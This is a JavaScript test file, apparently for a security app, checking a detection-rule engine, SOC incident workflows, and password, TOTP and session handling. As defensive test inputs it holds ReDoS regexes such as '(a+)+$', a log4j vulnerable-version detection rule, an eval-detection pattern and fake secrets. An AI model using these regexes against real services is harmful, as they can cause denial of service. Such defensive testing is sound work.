  check("research: valid rule passes validation", validateRule(hstsRule).ok);
  check("research: malformed rule rejected",
    !validateRule({ id: "bad", version: "1" }).ok
    && !validateRule({ ...hstsRule, condition: { field: "os.exec", op: "contains", value: "x" } }).ok
    && !validateRule({ ...hstsRule, condition: { field: "text", op: "eval", value: "x" } }).ok);
  let deep = { field: "text", op: "contains", value: "x" };
  for (let i = 0; i < 8; i++) deep = { not: deep };
  check("research: deep nesting rejected",
    !validateRule({ ...hstsRule, condition: deep }).ok);
  check("research: oversized rule rejected",
    !validateRule({ ...hstsRule, description: "x".repeat(70000) }).ok);
  check("research: dangerous regex rejected",
    rsRegexProblem("(a+)+$") !== null
    && rsRegexProblem("(a|aa)+$") !== null
    && rsRegexProblem("(a)\\1") !== null
    && rsRegexProblem("(?=a)b") !== null
    && rsRegexProblem("x".repeat(201)) !== null
    && rsRegexProblem("eval\\s*\\(") === null);
  check("research: rule with dangerous regex invalid",
    !validateRule({ ...hstsRule,
      condition: { field: "text", op: "regex", value: "(a+)+$" } }).ok);

  const saved = store.upsertRule("analyst", project.id, hstsRule);
  const hit = evaluateRule(saved,
    { kind: "headers", text: "HTTP/2 200\ncontent-type: text/html" });
  check("research: rule matches missing header with schema finding",
    hit.matched && hit.finding.findingId === "CUSTOM-001"
    && hit.finding.verification === "POTENTIAL" && hit.finding.cwe === "CWE-319");
  const miss = evaluateRule(saved, { kind: "headers",
    text: "strict-transport-security: max-age=31536000" });
  check("research: rule no-match on present header", !miss.matched);
  const depRule = store.upsertRule("analyst", project.id, {
    id: "CUSTOM-002", version: "1.0.0", title: "Old log4j",
    description: "log4j-core before 2.17.0", category: "dependency",
    severity: "CRITICAL", confidence: 90,
    condition: { all: [
      { field: "dependency.name", op: "contains", value: "log4j-core" },
      { field: "dependency.version", op: "version-in-range", value: ">=2.0.0 <2.17.0" },
    ] },
    evidenceRequirement: "manifest", falsePositiveNotes: "",
    remediation: "Upgrade log4j-core",
  });
  check("research: dependency version-range rule matches",
    evaluateRule(depRule, { kind: "manifest",
      text: "org.apache.logging.log4j:log4j-core 2.14.1" }).matched
    && !evaluateRule(depRule, { kind: "manifest",
      text: "org.apache.logging.log4j:log4j-core 2.17.0" }).matched);
  const apkRule = store.upsertRule("analyst", project.id, {
    id: "CUSTOM-003", version: "1.0.0", title: "Debuggable APK",
    description: "debuggable true", category: "apk", severity: "HIGH",
    confidence: 95,
    condition: { field: "manifest.debuggable", op: "equals", value: "true" },
    evidenceRequirement: "manifest", falsePositiveNotes: "debug builds",
    remediation: "Disable debuggable",
  });
  check("research: apk manifest flag rule matches",
    evaluateRule(apkRule, { kind: "apk",
      fields: { "manifest.debuggable": true } }).matched);
  const runAll = runRules(project.rules,
    { kind: "headers", text: "content-type: text/html" });
  check("research: runRules returns schema result",
    runAll.scannerId === "safephone-research"
    && runAll.findings.some((f) => f.findingId === "CUSTOM-001"));

  throws("research: suppression needs reason and future expiry",
    () => store.addSuppression("analyst", project.id,
      { ruleId: "CUSTOM-001", reason: "", expiresAt: "2999-01-01" }));
  store.addSuppression("analyst", project.id, {
    ruleId: "CUSTOM-001", reason: "local test site",
    expiresAt: new Date(Date.now() + 86400000).toISOString(),
  });
  const suppressed = evaluateRule(saved,
    { kind: "headers", text: "content-type: text/html" },
    project.suppressions);
  check("research: FP suppression applies with reason",
    suppressed.matched && suppressed.suppressed
    && suppressed.suppressionReason === "local test site");
  const expired = evaluateRule(saved,
    { kind: "headers", text: "content-type: text/html" },
    [{ ...project.suppressions[0], expiresAt: "2000-01-01T00:00:00Z" }]);
  check("research: expired suppression does not apply",
    expired.matched && !expired.suppressed);

  const v2 = { ...hstsRule, version: "2.0.0", severity: "HIGH" };
  const diff = diffRules(saved, { ...saved, ...v2 });
  check("research: rule version diff",
    diff.some((d) => d.field === "version")
    && diff.some((d) => d.field === "severity"));
  store.deprecateRule("analyst", project.id, "CUSTOM-003");
  check("research: deprecated rule does not run",
    !evaluateRule(project.rules.find((r) => r.id === "CUSTOM-003"),
      { kind: "apk", fields: { "manifest.debuggable": true } }).matched);
  store.setRuleEnabled("analyst", project.id, "CUSTOM-002", false);
  check("research: disabled rule does not run",
    !evaluateRule(project.rules.find((r) => r.id === "CUSTOM-002"),
      { kind: "manifest", text: "log4j-core 2.14.1" }).matched);
  store.setRuleEnabled("analyst", project.id, "CUSTOM-002", true);

  const pack = exportRulePack(project.rules);
  const imported = importRulePack(JSON.stringify(pack));
  check("research: rule pack round-trip with integrity",
    imported.integrity === "verified"
    && imported.rules.length === project.rules.length);
  throws("research: tampered rule pack rejected", () => {
    const bad = { ...pack, rules: pack.rules.map((r, i) =>
      i === 0 ? { ...r, severity: "LOW" } : r) };
    importRulePack(JSON.stringify(bad));
  });
  const intoOther = store.importPack("admin", other.id, JSON.stringify(pack));
  check("research: pack imports into another project",
    intoOther.imported === project.rules.length
    && store.project(other.id).rules.length === project.rules.length
    && store.project(project.id).rules.length === project.rules.length);

  store.addTestCase("analyst", project.id, {
    ruleId: "CUSTOM-001", name: "missing hsts",
    sample: { kind: "headers", text: "content-type: text/html" },
    expected: "no-match", // suppressed in this project
  });
  store.addTestCase("analyst", project.id, {
    ruleId: "CUSTOM-002", name: "old log4j",
    sample: { kind: "manifest", text: "log4j-core 2.14.1" },
    expected: "match",
  });
  store.addTestCase("analyst", project.id, {
    ruleId: "CUSTOM-002", name: "fixed log4j",
    sample: { kind: "manifest", text: "log4j-core 2.17.0" },
    expected: "no-match",
  });
  const regression = runRuleRegression(project);
  check("research: rule regression passes stored cases",
    regression.total === 3 && regression.passed === 3);

  const mkFinding = (id, ref) => ({
    findingId: id, scannerId: "test", category: "x", severity: "HIGH",
    confidence: 90, reference: { kind: "file", value: ref },
    evidence: `evidence ${id}`, explanation: { bn: "x", en: "x" },
    remediation: { bn: "y", en: "y" }, engineVersion: "2.0.0",
  });
  const snapA = store.addSnapshot("analyst", project.id, "A", "site",
    [mkFinding("HDR-001", "a"), mkFinding("HDR-003", "b")]);
  const snapB = store.addSnapshot("analyst", project.id, "B", "site",
    [mkFinding("HDR-003", "b")]);
  const snapC = store.addSnapshot("analyst", project.id, "C", "site",
    [mkFinding("HDR-001", "a"), mkFinding("API-024", "c")]);
  const diffAB = compareSnapshots(snapA, snapB);
  check("research: regression new/fixed/still-open",
    diffAB.fixedFindings.length === 1 && diffAB.stillOpen.length === 1
    && diffAB.newFindings.length === 0
    && diffAB.remediationVerification[0].label.includes("snapshot evidence"));
  const diffBC = compareSnapshots(snapB, snapC, snapA);
  check("research: reintroduced finding detected",
    diffBC.reintroduced.length === 1
    && diffBC.reintroduced[0].findingId === "HDR-001"
    && diffBC.newFindings.length === 1
    && diffBC.fixedFindings.length === 1);

  const baseline = store.addBaseline("analyst", project.id, {
    label: "prod", targetType: "config", target: "site",
    items: { hsts: "on", csp: "strict" },
    findings: [mkFinding("HDR-001", "a")],
  });
  const drift = baselineDrift(baseline,
    { hsts: "off", extra: "1" }, [mkFinding("API-024", "c")]);
  check("research: baseline drift items and findings",
    drift.addedItems.includes("extra") && drift.removedItems.includes("csp")
    && drift.changedItems[0].key === "hsts"
    && drift.findings.newFindings.length === 1
    && drift.findings.fixedFindings.length === 1);

  const vuln = store.addVuln("analyst", project.id, {
    product: "example-lib", affectedVersion: "1.0.0",
    category: "xss", description: "reflected input",
    evidence: "manual test", reproductionStatus: "reproduced",
    impact: "session theft", cwe: "CWE-79", cveId: "CVE-2021-44228",
    remediation: "encode output", disclosureStatus: "private",
  });
  check("research: user CVE labelled unverified without intel",
    vuln.cveStatus === "unverified" && vuln.id.startsWith("RSR-"));
  throws("research: invented-format CVE rejected",
    () => store.addVuln("analyst", project.id, {
      product: "x", affectedVersion: "1", category: "x",
      description: "x", evidence: "", reproductionStatus: "not-attempted",
      impact: "", cveId: "CVE-FAKE-1", remediation: "",
      disclosureStatus: "private",
    }));
  const emptyCorr = correlateIndicators(
    [{ type: "cve", value: "CVE-2021-44228" }], null);
  check("research: intel correlation honest empty state",
    emptyCorr.hits[0].status === "no-data" && emptyCorr.recordCount === 0);
  const intel = new IntelStore();
  intel.merge(parseDataset(osvLog4j, "OSV fixture"), "OSV fixture");
  const corr = correlateIndicators([
    { type: "cve", value: "CVE-2021-44228" },
    { type: "package", value: "log4j-core" },
    { type: "domain", value: "unknown.example" },
    { type: "ip", value: "203.0.113.10" },
  ], intel);
  check("research: intel correlation matched/no-match/unsupported",
    corr.hits[0].status === "matched" && corr.hits[1].status === "matched"
    && corr.hits[2].status === "no-match"
    && corr.hits[3].status === "unsupported" && corr.recordCount === 1);
  const vulnMatched = store.addVuln("analyst", project.id, {
    product: "log4j-core", affectedVersion: "2.14.1", category: "rce",
    description: "known issue", evidence: "intel fixture",
    reproductionStatus: "not-attempted", impact: "rce",
    cveId: "CVE-2021-44228", remediation: "upgrade",
    disclosureStatus: "disclosed",
  }, intel);
  check("research: CVE matched in imported intel labelled",
    vulnMatched.cveStatus === "matched-in-imported-intel");

  const ev = store.addEvidence("analyst", project.id, "capture",
    "hello evidence", "note");
  check("research: evidence hash preserved and verifiable",
    /^[0-9a-f]{64}$/.test(ev.sha256)
    && store.verifyEvidence(project.id, ev.id, "hello evidence")
    && !store.verifyEvidence(project.id, ev.id, "tampered"));
  store.addExperiment("analyst", project.id, "Exp 1", "hypothesis");
  store.addNote("analyst", project.id, "Note", "api_key = \"supersecretvalue123\"");
  store.addReproduction("analyst", project.id, {
    title: "Repro", steps: "step 1", status: "reproduced",
    observed: "seen",
  });
  check("research: note secrets redacted",
    !JSON.stringify(project.notes).includes("supersecretvalue123"));
  throws("research: viewer cannot edit project",
    () => store.addNote("viewer", project.id, "x", "y"));
  store.setPermissions("admin", project.id,
    { editRole: "admin", runRole: "viewer" });
  throws("research: per-project edit permission enforced",
    () => store.addNote("analyst", project.id, "x", "y"));
  store.setPermissions("admin", project.id,
    { editRole: "analyst", runRole: "analyst" });

  const job = store.queueJob("analyst", project.id, "regression");
  const doneJob = await store.runJob(job.id);
  check("research: automation job completes with history",
    doneJob.status === "done" && doneJob.result.includes("passed")
    && project.history.some((h) => h.action === "job-finished"));
  const depJob = store.queueJob("analyst", project.id,
    "dependency-recheck", "log4j-core 2.14.1");
  const depDone = await store.runJob(depJob.id, intel);
  check("research: dependency recheck job uses imported intel",
    depDone.status === "done" && depDone.result.includes("1 matched"));
  const cancelJob = store.queueJob("analyst", project.id, "rule-validation");
  store.cancelJob(cancelJob.id);
  check("research: queued job cancellable",
    store.jobs.find((j) => j.id === cancelJob.id).status === "cancelled");
  const pauseJob = store.queueJob("analyst", project.id, "rule-validation");
  const running = store.runJob(pauseJob.id);
  store.pauseJob(pauseJob.id);
  await new Promise((r) => setTimeout(r, 20));
  const wasPaused = store.jobs.find((j) => j.id === pauseJob.id).status === "paused"
    || store.jobs.find((j) => j.id === pauseJob.id).status === "done";
  store.resumeJob(pauseJob.id);
  const pauseDone = await running;
  check("research: automation pause/resume does not hang",
    wasPaused && pauseDone.status === "done");

  for (const kind of RESEARCH_REPORT_KINDS) {
    const md = researchReportMarkdown(store, project.id, kind, intel);
    check(`research: report ${kind} generates with limitations`,
      md.length > 200 && md.includes("Limitations"));
  }
  const coverage = researchReportData(store, project.id, "detection-coverage");
  check("research: coverage report shape",
    coverage.builtinFamilies.length === 24 && coverage.customRules >= 3);
  check("research: reports never claim confirmed CVE from user input",
    !researchReportMarkdown(store, project.id, "vuln-research")
      .includes("publicly confirmed"));

  const restored = ResearchStore.deserialize(store.serialize());
  check("research: serialize round-trip keeps projects and rules",
    restored.projects.length === 2
    && restored.project(project.id).rules.length === project.rules.length
    && restored.project(project.id).evidence[0].sha256 === ev.sha256);
  check("research: corrupt stored data yields empty store",
    ResearchStore.deserialize("{broken").projects.length === 0);
  check("research: history recorded",
    project.history.length >= 10
    && project.history.some((h) => h.action === "rule-saved"));
}

/* Phase 24 SOC & incident response */
{
  const soc = new SocStore();
  const t0 = Date.parse("2026-12-23T10:00:00Z");
  check("soc: empty store has no fabricated data",
    soc.summary().events === 0 && soc.alerts.length === 0
    && soc.incidents.length === 0);
  check("soc: event validation rejects bad severity/confidence/time",
    !socValidateEventInput({ title: "x", type: "web",
      sourceModule: "m", severity: "SEVERE" }).ok
    && !socValidateEventInput({ title: "x", type: "web",
      sourceModule: "m", severity: "HIGH", confidence: 101 }).ok
    && !socValidateEventInput({ title: "x", type: "web",
      sourceModule: "m", severity: "HIGH", timestamp: "not-a-date" }).ok
    && socValidateEventInput({ title: "x", type: "web",
      sourceModule: "m", severity: "HIGH" }).ok);
  const finding = (id, sev, ref, evidence) => ({
    findingId: id, scannerId: "web-headers", category: "http",
    severity: sev, confidence: 90,
    reference: { kind: "host", value: ref }, evidence,
    explanation: { bn: "ব্যাখ্যা", en: "Explanation" },
    remediation: { bn: "ঠিক করুন", en: "Fix it" },
    engineVersion: "2.0.0",
  });
  const result = { schemaVersion: "1.0.0", scannerId: "web-headers",
    engineVersion: "2.0.0",
    findings: [finding("HDR-001", "HIGH", "example.com",
      "missing hsts token=supersecretvalue"),
      finding("HDR-003", "MEDIUM", "example.com", "missing csp")] };
  const ing1 = soc.ingestFindings("analyst", [result], undefined, t0);
  check("soc: session findings become labelled events + threshold alert",
    ing1.added === 2 && ing1.alertsCreated === 1
    && soc.events.every((e) => e.sourceKind === "session")
    && soc.alerts[0].severity === "HIGH");
  check("soc: evidence secret redacted in event detail",
    !soc.events[0].detail.includes("supersecretvalue"));
  const ing2 = soc.ingestFindings("analyst", [result], undefined, t0 + 1000);
  check("soc: duplicate events deduped with occurrences",
    ing2.added === 0 && ing2.duplicates === 2
    && soc.events[0].occurrences === 2 && soc.alerts.length === 1);
  const imp = soc.importJson("investigator", JSON.stringify({ events: [
    { title: "Suspicious login pattern", type: "api", severity: "CRITICAL",
      sourceModule: "api-security", assetLabel: "host:example.com",
      ruleId: "API-024", confidence: 95,
      timestamp: "2026-12-23T10:30:00Z", ioc: "203.0.113.9" },
    { title: "bad", type: "api", severity: "WRONG",
      sourceModule: "api-security" },
  ] }), t0 + 2000);
  check("soc: import counts malformed rejected, creates critical alert",
    imp.added === 1 && imp.rejected === 1 && imp.alertsCreated === 1
    && soc.events.at(-1).sourceKind === "import");
  const manual = soc.addManualEvent("analyst", {
    title: "User reported phishing mail", type: "report",
    severity: "HIGH", sourceModule: "manual-entry",
    assetLabel: "host:example.com", ruleId: "HDR-001", confidence: 80,
    timestamp: "2026-12-23T11:00:00Z",
  }, t0 + 3000);
  check("soc: manual event labelled and grouped into existing alert",
    manual.sourceKind === "manual"
    && soc.alerts.some((a) => a.eventIds.includes(manual.id)
      && a.eventIds.length === 2));
  throws("soc: auditor cannot ingest",
    () => soc.addManualEvent("auditor", { title: "x", type: "web",
      severity: "LOW", sourceModule: "m" }));
  check("soc: role matrix auditor read-only, admin approves",
    socCan("auditor", "view") && !socCan("auditor", "investigate")
    && socCan("administrator", "approve")
    && !socCan("analyst", "approve"));
  const corr = soc.correlate("investigator", 24, t0 + 4000);
  check("soc: correlation explains shared keys, needs-review language",
    corr.length >= 1 && corr[0].eventIds.length >= 3
    && corr[0].explanation.includes("not a verdict")
    && corr[0].label.includes("needs review")
    && !corr[0].label.toLowerCase().includes("malicious"));
  const alert = soc.alerts.find((a) => a.severity === "CRITICAL");
  soc.assignAlert("analyst", alert.id, "investigator-1", t0 + 5000);
  soc.acknowledgeAlert("analyst", alert.id, t0 + 6000);
  check("soc: alert assign + acknowledge with history",
    alert.assignee === "investigator-1"
    && alert.status === "acknowledged" && alert.history.length >= 3);
  throws("soc: suppression requires reason and future expiry",
    () => soc.suppressAlert("analyst", alert.id, "",
      new Date(t0 + 86400000).toISOString(), t0));
  soc.suppressAlert("analyst", alert.id, "known maintenance",
    new Date(t0 + 7 * 86400000).toISOString(), t0 + 7000);
  check("soc: suppression records justification and expiry",
    alert.status === "suppressed"
    && alert.suppression.reason === "known maintenance");
  soc.escalateAlert("analyst", alert.id, "exposure confirmed", t0 + 8000);
  check("soc: escalation raises status (severity capped at CRITICAL)",
    alert.status === "escalated" && alert.severity === "CRITICAL");
  throws("soc: alert closure requires reason",
    () => soc.closeAlert("analyst", alert.id, "", t0));
  const incident = soc.createIncident("investigator", {
    title: "Example.com exposure", alertIds: [alert.id],
    correlationId: corr[0].id, investigator: "investigator-1",
  }, t0 + 9000);
  check("soc: incident from alert+correlation inherits severity/assets",
    incident.severity === "CRITICAL"
    && incident.affectedAssets.includes("host:example.com")
    && alert.incidentId === incident.id);
  throws("soc: incident lifecycle cannot skip stages",
    () => soc.transitionIncident("investigator", incident.id,
      "containment", "skip", t0));
  for (const stage of ["triage", "investigation", "containment",
    "eradication", "recovery", "verification"]) {
    soc.transitionIncident("investigator", incident.id, stage,
      `moved to ${stage}`, t0 + 10000);
  }
  throws("soc: closing requires resolution",
    () => soc.transitionIncident("investigator", incident.id,
      "closed", "", t0));
  soc.transitionIncident("investigator", incident.id, "closed",
    "Headers fixed and verified", t0 + 11000);
  check("soc: incident lifecycle completes with resolution",
    incident.status === "closed" && Boolean(incident.closedAt));
  throws("soc: reopen requires reason",
    () => soc.transitionIncident("investigator", incident.id,
      "investigation", "", t0));
  soc.transitionIncident("investigator", incident.id, "investigation",
    "Finding reappeared", t0 + 12000);
  check("soc: incident reopen recorded",
    incident.status === "investigation" && incident.reopenCount === 1);
  const hash = "a".repeat(64);
  const linkInput = { evidenceId: "EV-001", caseId: "CASE-001",
    sha256: hash, custodyRef: "custody:seq-3", label: "capture" };
  const link = soc.linkEvidence("investigator", incident.id,
    linkInput, t0 + 13000);
  linkInput.sha256 = "b".repeat(64);
  check("soc: evidence link immutable copy, input mutation ignored",
    link.sha256 === hash && Object.isFrozen(link)
    && incident.evidenceLinks[0].sha256 === hash);
  throws("soc: evidence link rejects bad hash",
    () => soc.linkEvidence("investigator", incident.id,
      { evidenceId: "EV-002", sha256: "xyz" }, t0));
  check("soc: eight built-in recommendation-only playbooks",
    SOC_BUILTIN_PLAYBOOKS.length === 8
    && SOC_BUILTIN_PLAYBOOKS.every((pb) =>
      pb.permittedActions.join(" ").includes("Recommendation-only")));
  const run = soc.startPlaybook("investigator", incident.id,
    "PB-WEBSITE", t0 + 14000);
  soc.completePlaybookStep("investigator", run.id, "capture",
    "headers attached", t0 + 15000);
  throws("soc: sensitive playbook step blocked without approval",
    () => soc.completePlaybookStep("investigator", run.id, "fix",
      "done", t0));
  throws("soc: analyst cannot approve sensitive step",
    () => soc.approvePlaybookStep("analyst", run.id, "fix",
      "ok", t0));
  soc.approvePlaybookStep("administrator", run.id, "fix",
    "approved change window", t0 + 16000);
  soc.completePlaybookStep("investigator", run.id, "fix",
    "human applied fix outside tool", t0 + 17000);
  check("soc: approval record enables sensitive step completion",
    soc.playbookProgress(run.id).done === 2
    && run.approvals.length === 1);
  check("soc: custom playbook validation",
    socValidatePlaybook({ id: "PB-X", name: "X", category: "web",
      trigger: "t", requiredEvidence: [], permittedActions: ["review"],
      approvalRequirements: "admin", rollback: "undo",
      completionCriteria: "done",
      steps: [{ id: "s1", title: "Step" }] }).ok
    && !socValidatePlaybook({ id: "PB-X" }).ok);
  const importedPb = soc.importPlaybook("administrator", JSON.stringify({
    id: "PB-CUSTOM", name: "Custom review", category: "web",
    trigger: "alert", requiredEvidence: ["note"],
    permittedActions: ["Recommendation-only review"],
    approvalRequirements: "admin", rollback: "none",
    completionCriteria: "reviewed",
    steps: [{ id: "review", title: "Review" }],
  }), t0 + 18000);
  check("soc: custom playbook import/export round-trip",
    importedPb.builtin === false
    && JSON.parse(soc.exportPlaybook("PB-CUSTOM")).id === "PB-CUSTOM");
  check("soc: notifications contain no evidence or secret",
    soc.notifications.length >= 2
    && soc.notifications.every((n) =>
      !n.text.includes("supersecret") && !n.text.includes("missing")));
  const beforeNotes = soc.notifications.length;
  soc.evaluateAlerts("analyst", t0 + 19000);
  check("soc: notification/alert dedup on re-evaluate",
    soc.notifications.length === beforeNotes);
  soc.updatePolicies("administrator",
    { quietStartHour: 0, quietEndHour: 23 }, t0 + 20000);
  const quietEvent = soc.addManualEvent("analyst", {
    title: "Quiet hours probe", type: "web", severity: "CRITICAL",
    sourceModule: "manual-entry", assetLabel: "host:quiet.example",
    confidence: 99, timestamp: "2026-12-23T12:00:00Z",
  }, t0 + 21000);
  check("soc: quiet hours suppress notification delivery flag",
    soc.notifications.at(-1).suppressedByQuietHours === true
    && quietEvent.status === "alerted");
  soc.updatePolicies("administrator",
    { quietStartHour: null, quietEndHour: null }, t0 + 22000);
  throws("soc: policy change requires administrator",
    () => soc.updatePolicies("analyst", { retentionDays: 30 }, t0));
  const timeline = soc.incidentTimeline(incident.id);
  check("soc: incident timeline reconstructs events and actions",
    timeline.length >= 8
    && timeline.some((e) => e.action === "evidence-linked")
    && timeline.every((e, i) => i === 0
      || timeline[i - 1].at <= e.at));
  for (const kind of SOC_REPORT_KINDS) {
    const md = socReportMarkdown(soc, kind,
      { date: "2026-12-23", incidentId: incident.id });
    check(`soc: report ${kind} generates with limitations`,
      md.length > 200 && md.includes("Limitations"));
  }
  const daily = socReportData(soc, "daily", { date: "2026-12-23" });
  check("soc: daily report uses real events of that date",
    daily.events.length === soc.events.length);
  const restored = SocStore.deserialize(soc.serialize());
  check("soc: serialize round-trip keeps incidents and evidence links",
    restored.incidents.length === 1
    && restored.incidents[0].evidenceLinks[0].sha256 === hash
    && Object.isFrozen(restored.incidents[0].evidenceLinks[0]));
  check("soc: corrupt stored data yields empty store",
    SocStore.deserialize("{broken").events.length === 0);
  check("soc: audit log ordered and complete",
    soc.audit.length >= 15
    && soc.audit.every((a, i) => i === 0 || soc.audit[i - 1].at <= a.at));
  const old = new SocStore();
  old.addManualEvent("analyst", { title: "old low", type: "web",
    severity: "LOW", sourceModule: "m",
    timestamp: "2020-01-01T00:00:00Z" }, Date.parse("2020-01-01T00:00:00Z"));
  old.closeEvent("analyst", old.events[0].id,
    Date.parse("2020-01-02T00:00:00Z"));
  const pruned = old.pruneRetention("administrator", t0);
  check("soc: retention prunes only old closed records",
    pruned.events === 1 && old.events.length === 0);
}



/* Phase 25 identity / MFA / sessions / zero trust */
{
  const throwsAsync = async (name, fn) => {
    try { await fn(); check(name, false); } catch { check(name, true); }
  };
  check("identity: PBKDF2 default iterations are strong",
    PBKDF2_ITERATIONS >= 600000);
  const derived1 = await pbkdf2Hex("correct horse battery",
    "00112233445566778899aabbccddeeff", 1000);
  const derived2 = await pbkdf2Hex("correct horse battery",
    "ffeeddccbbaa99887766554433221100", 1000);
  check("identity: PBKDF2 salt changes verifier",
    derived1 !== derived2 && derived1.length === 64);
  check("identity: base32 round-trip",
    new TextDecoder().decode(base32Decode(
      base32Encode(new TextEncoder().encode("SafePhone"))))
      === "SafePhone");
  // RFC 4226 / 6238 test vectors (secret ASCII 12345678901234567890)
  const rfcSecret = "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ";
  check("identity: HOTP RFC4226 counter 0",
    await hotpCode(rfcSecret, 0) === "755224");
  check("identity: HOTP RFC4226 counter 1",
    await hotpCode(rfcSecret, 1) === "287082");
  check("identity: TOTP RFC6238 T=59 (8 digits)",
    await totpCode(rfcSecret, 59000, 8) === "94287082");
  check("identity: TOTP RFC6238 T=1111111109 (8 digits)",
    await totpCode(rfcSecret, 1111111109000, 8) === "07081804");
  check("identity: TOTP verify window",
    await totpVerify(rfcSecret,
      await totpCode(rfcSecret, 59000), 59000 + 30000) !== null);
  check("identity: TOTP wrong code rejected",
    await totpVerify(rfcSecret, "000000", 59000) === null
    || await totpCode(rfcSecret, 59000) === "000000");

  const caps = identityCapabilities(
    { publicKeyCredential: undefined, secureContext: false,
      webCrypto: true });
  check("identity: passkey capability honest, no fake enrollment",
    caps.passkeyEnrollment === "not-implemented"
    && caps.biometric.includes("not-implemented"));

  const idStore = new IdentityStore({ iterations: 1000 });
  check("identity: disabled by default, tools keep working",
    idStore.enabled === false
    && idStore.authorize("", "data.export").allowed === true);
  await throwsAsync("identity: short password rejected",
    () => idStore.enableIdentity("mdadmin", "short"));
  const t0 = Date.parse("2026-12-23T10:00:00Z");
  await idStore.enableIdentity("mdadmin",
    "correct horse battery staple", t0);
  check("identity: enabled with first administrator",
    idStore.enabled && idStore.users[0].role === "administrator");
  await throwsAsync("identity: cannot enable twice",
    () => idStore.enableIdentity("other", "another long password"));
  check("identity: no plaintext password in storage",
    !idStore.serialize().includes("correct horse"));
  await throwsAsync("identity: wrong password rejected",
    () => idStore.login("mdadmin", "wrong password here",
      { nowMs: t0 + 1000 }));
  const login = await idStore.login("mdadmin",
    "correct horse battery staple",
    { deviceLabel: "Redmi 14C", nowMs: t0 + 2000 });
  check("identity: login creates hashed session",
    login.token.length === 64
    && !idStore.serialize().includes(login.token)
    && idStore.validateSession(login.token, t0 + 3000) !== null);
  check("identity: role permission matrix",
    identityRoleCan("administrator", "admin.users")
    && !identityRoleCan("readonly", "data.export")
    && identityRoleCan("investigator", "evidence.export")
    && !identityRoleCan("auditor", "plugin.manage"));
  check("identity: admin sensitive action allowed when fresh",
    idStore.authorize(login.token, "admin.users",
      { nowMs: t0 + 4000 }).allowed === true);
  check("identity: sensitive action denied after step-up window",
    idStore.authorize(login.token, "admin.users",
      { nowMs: t0 + 10 * 60000 }).allowed === false);
  await idStore.stepUp(login.token,
    { password: "correct horse battery staple" }, t0 + 10 * 60000);
  check("identity: step-up restores sensitive access",
    idStore.authorize(login.token, "admin.users",
      { nowMs: t0 + 10 * 60000 + 1000 }).allowed === true);
  const analyst = await idStore.createUser(login.token, {
    username: "analyst1", password: "analyst long password",
    role: "analyst", scopes: ["case-1"],
  }, t0 + 10 * 60000 + 2000);
  check("identity: admin creates scoped analyst",
    analyst.role === "analyst" && analyst.scopes[0] === "case-1");
  const analystLogin = await idStore.login("analyst1",
    "analyst long password", { nowMs: t0 + 11 * 60000 });
  check("identity: scoped access allowed in scope",
    idStore.authorize(analystLogin.token, "case.access",
      { resourceScope: "case-1", nowMs: t0 + 11 * 60000 })
      .allowed === true);
  check("identity: cross-project access denied (isolation)",
    idStore.authorize(analystLogin.token, "case.access",
      { resourceScope: "case-2", nowMs: t0 + 11 * 60000 })
      .allowed === false);
  check("identity: analyst cannot admin (bypass attempt denied)",
    idStore.authorize(analystLogin.token, "admin.users",
      { nowMs: t0 + 11 * 60000 }).allowed === false);
  await throwsAsync("identity: analyst cannot create users",
    () => idStore.createUser(analystLogin.token, {
      username: "evil", password: "evil long password",
      role: "administrator" }, t0 + 11 * 60000));
  check("identity: policy decisions logged with reasons",
    idStore.policyLog.length >= 5
    && idStore.policyLog.every((d) => d.reasons.length > 0));

  // MFA enrollment: not enabled until verified
  const enrollment = idStore.beginTotpEnrollment(
    analystLogin.token, t0 + 12 * 60000);
  check("identity: MFA not enabled before confirmation",
    idStore.user("analyst1").mfaEnabled === false
    && enrollment.otpauthUri.startsWith("otpauth://totp/"));
  await throwsAsync("identity: wrong enrollment code rejected",
    () => idStore.confirmTotpEnrollment(analystLogin.token,
      "000000", t0 + 12 * 60000));
  const mfaTime = t0 + 12 * 60000;
  const code = await totpCode(enrollment.secretBase32, mfaTime);
  const confirmed = await idStore.confirmTotpEnrollment(
    analystLogin.token, code, mfaTime);
  check("identity: MFA enabled after verification + recovery codes",
    idStore.user("analyst1").mfaEnabled === true
    && confirmed.recoveryCodes.length === 10);
  check("identity: recovery codes stored hashed only",
    confirmed.recoveryCodes.every(
      (c) => !idStore.serialize().includes(c)));
  await throwsAsync("identity: MFA login requires second factor",
    () => idStore.login("analyst1", "analyst long password",
      { nowMs: mfaTime + 60000 }));
  const replayCode = await totpCode(
    enrollment.secretBase32, mfaTime + 60000);
  const mfaLogin = await idStore.login("analyst1",
    "analyst long password",
    { totpCode: replayCode, nowMs: mfaTime + 60000 });
  check("identity: MFA login succeeds with TOTP",
    Boolean(mfaLogin.session.mfaVerifiedAt));
  await throwsAsync("identity: TOTP replay rejected",
    () => idStore.login("analyst1", "analyst long password",
      { totpCode: replayCode, nowMs: mfaTime + 61000 }));
  const recoveryLogin = await idStore.login("analyst1",
    "analyst long password",
    { recoveryCode: confirmed.recoveryCodes[0],
      nowMs: mfaTime + 120000 });
  check("identity: recovery code login works once",
    Boolean(recoveryLogin.token));
  await throwsAsync("identity: recovery code cannot be reused",
    () => idStore.login("analyst1", "analyst long password",
      { recoveryCode: confirmed.recoveryCodes[0],
        nowMs: mfaTime + 180000 }));

  // Sessions: expiry, idle, revocation, rotation
  check("identity: session expires after TTL",
    idStore.validateSession(login.token, t0 + 13 * 3600000) === null);
  const idleLogin = await idStore.login("mdadmin",
    "correct horse battery staple", { nowMs: t0 + 20 * 60000 });
  check("identity: idle timeout invalidates session",
    idStore.validateSession(idleLogin.token,
      t0 + 20 * 60000 + 31 * 60000) === null);
  const rotateLogin = await idStore.login("mdadmin",
    "correct horse battery staple", { nowMs: t0 + 21 * 60000 });
  const rotated = idStore.rotateSession(
    rotateLogin.token, t0 + 21 * 60000 + 1000);
  check("identity: session rotation invalidates old token",
    idStore.validateSession(rotateLogin.token,
      t0 + 21 * 60000 + 2000) === null
    && idStore.validateSession(rotated.token,
      t0 + 21 * 60000 + 2000) !== null);
  idStore.logout(rotated.token, t0 + 22 * 60000);
  check("identity: logout invalidates session",
    idStore.validateSession(rotated.token,
      t0 + 22 * 60000 + 1000) === null);

  // Lockout
  const lockStore = new IdentityStore({ iterations: 1000 });
  await lockStore.enableIdentity("boss", "boss long password", t0);
  for (let i = 0; i < 5; i++) {
    await lockStore.login("boss", "wrong password attempt",
      { nowMs: t0 + i * 1000 }).catch(() => undefined);
  }
  await throwsAsync("identity: lockout after repeated failures",
    () => lockStore.login("boss", "boss long password",
      { nowMs: t0 + 10000 }));
